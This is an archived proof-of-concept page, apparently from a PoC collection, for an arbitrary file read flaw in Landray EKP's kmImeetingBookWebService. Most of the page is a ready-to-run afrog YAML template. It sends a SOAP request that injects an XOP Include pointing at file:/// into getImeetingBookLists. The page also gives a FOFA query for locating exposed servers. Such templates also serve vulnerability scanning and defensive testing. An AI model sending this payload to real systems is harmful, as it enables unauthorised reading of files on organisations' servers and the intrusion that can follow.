---
title: 'landray-oa-kmImeetingBookWebService-fileread: Landray OA kmImeetingBookWebService File Read'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-kmImeetingBookWebService-fileread.yaml
biupoc_url: https://poc.biu.life/ti/BQNiE3yTIujEvSCd4LKaxijafhdqm3_cnN4up5YE0stCIfnz72PX1XNhbI97wEEsANYEwkjWl0qxcBwMy-wJW3ZojW-E0lOjgFOb_njcSFn0K0AHI5Ro
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://cn-sec.com/archives/3746470.html
- https://cmd.clicksun.com.cn/mis/bbs/showapp.asp?id=28573
- https://cn-sec.com/archives/3541697.html
- https://github.com/projectdiscovery/nuclei-templates/issues/1399
- https://nvd.nist.gov/vuln/detail/CVE-2022-34924
---

# landray-oa-kmImeetingBookWebService-fileread: Landray OA kmImeetingBookWebService File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BQNiE3yTIujEvSCd4LKaxijafhdqm3_cnN4up5YE0stCIfnz72PX1XNhbI97wEEsANYEwkjWl0qxcBwMy-wJW3ZojW-E0lOjgFOb_njcSFn0K0AHI5Ro) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Landray OA System kmImeetingBookWebService interface has an arbitrary file read vulnerability.The vulnerability exists in the getImeetingBookLists method which can be exploited to read arbitrary files on the system.fofa: body="Com_Parameter"

## PoC

```yaml
id: landray-oa-kmImeetingBookWebService-fileread
info:
  name: Landray OA kmImeetingBookWebService File Read
  author: ZacharyZcR
  severity: high
  verified: true
  description: |-
    Landray OA System kmImeetingBookWebService interface has an arbitrary file read vulnerability.
    The vulnerability exists in the getImeetingBookLists method which can be exploited to read arbitrary files on the system.
    fofa: body="Com_Parameter"
  reference:
    - https://github.com/wy876/POC/blob/9f20511bb02d7babac30c47f48a72d427b7f5a3b/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
  tags: landray,fileread
  created: 2024/12/30

set:
  rboundary: randomLowercase(8)
  hostname: request.url.host
rules:
  r0:
    request:
      raw: |-
        POST /sys/webservice/kmImeetingBookWebService HTTP/1.1
        Host: {{hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/35.0.3319.102 Safari/537.36
        Connection: close
        Content-Type: multipart/related; boundary=----{{rboundary}}
        SOAPAction: ""
        Accept-Encoding: gzip, deflate

        ------{{rboundary}}
        Content-Disposition: form-data; name="a"

        <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://webservice.imeeting.km.kmss.landray.com/">
        <soapenv:Header/>
        <soapenv:Body>
            <web:getImeetingBookLists>
                <arg0>
                    <beginTimeStamp>a</beginTimeStamp>
                    <count><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///"/></count>
                </arg0>
            </web:getImeetingBookLists>
        </soapenv:Body>
        </soapenv:Envelope>
        ------{{rboundary}}--
    expression: response.status == 500 && response.body.bcontains(b'Unmarshalling Error')

expression: r0()
```

独立文件：[`pocs/2025/2025_landray-oa-kmimeetingbookwebservice-fileread-landray-oa-kmimeetingbookwebservice-file-read.yaml`](../../pocs/2025/2025_landray-oa-kmimeetingbookwebservice-fileread-landray-oa-kmimeetingbookwebservice-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-kmImeetingBookWebService-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://cn-sec.com/archives/3746470.html
- https://cmd.clicksun.com.cn/mis/bbs/showapp.asp?id=28573
- https://cn-sec.com/archives/3541697.html
- https://github.com/projectdiscovery/nuclei-templates/issues/1399
- https://nvd.nist.gov/vuln/detail/CVE-2022-34924
